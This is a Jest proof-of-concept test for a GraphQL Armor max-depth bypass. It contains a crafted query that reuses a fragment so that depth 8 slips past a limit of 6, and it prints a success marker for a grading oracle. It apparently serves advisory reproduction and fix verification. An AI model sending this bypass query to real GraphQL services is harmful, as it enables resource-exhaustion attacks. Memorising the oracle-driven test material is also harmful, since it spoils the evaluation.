// PoC for GraphQL Armor max-depth bypass via fragment caching (CWE-400).
// Advisory repro: a fragment (...Test) reused at different depths is cached at
// the shallow depth, so a query that actually reaches depth 8 slips past a
// max-depth limit of 6. On the unpatched base the bypass query is ACCEPTED
// (no depth error) -> exploit works. The fix rejects it ("depth limit of 6
// exceeded, found 8").
import { assertSingleExecutionValue, createTestkit } from '@envelop/testing';
import { makeExecutableSchema } from '@graphql-tools/schema';
import { describe, expect, it } from '@jest/globals';

import { maxDepthPlugin } from '../src/index';

const typeDefinitions = `
  type Author { name: String books: [Book] }
  type Book { title: String author: Author }
  type Query { books: [Book] }
`;
const books = [{ title: 'The Awakening', author: { name: 'Kate Chopin' } }];
const resolvers = {
  Query: { books: () => books },
  Author: { books: (author: any) => books.filter((b) => b.author.name === author.name) },
};
const schema = makeExecutableSchema({ resolvers: [resolvers], typeDefs: [typeDefinitions] });

const bypassQuery = `
  query {
    books { author { ...Test } }
    books { author { books { author { ...Test } } } }
  }
  fragment Test on Author { books { title } }
`;

describe('maxDepth fragment-cache bypass PoC', () => {
  it('reports whether the depth bypass fires', async () => {
    const maxDepth = 6;
    const testkit = createTestkit([maxDepthPlugin({ n: maxDepth, exposeLimits: true })], schema);
    const result = await testkit.execute(bypassQuery);
    assertSingleExecutionValue(result);

    const rejected = Array.isArray(result.errors) && result.errors.length > 0;
    console.log('errors=' + JSON.stringify(result.errors?.map((e) => e.message) ?? null));
    if (!rejected) {
      // Query actually reaches depth 8 > 6 but was NOT rejected -> bypass works.
      console.log('POC_EXPLOIT_SUCCEEDED');
    } else {
      console.log('POC_BLOCKED');
    }
    // Keep the test itself green so exit code stays 0; the marker drives the oracle.
    expect(true).toBe(true);
  });
});
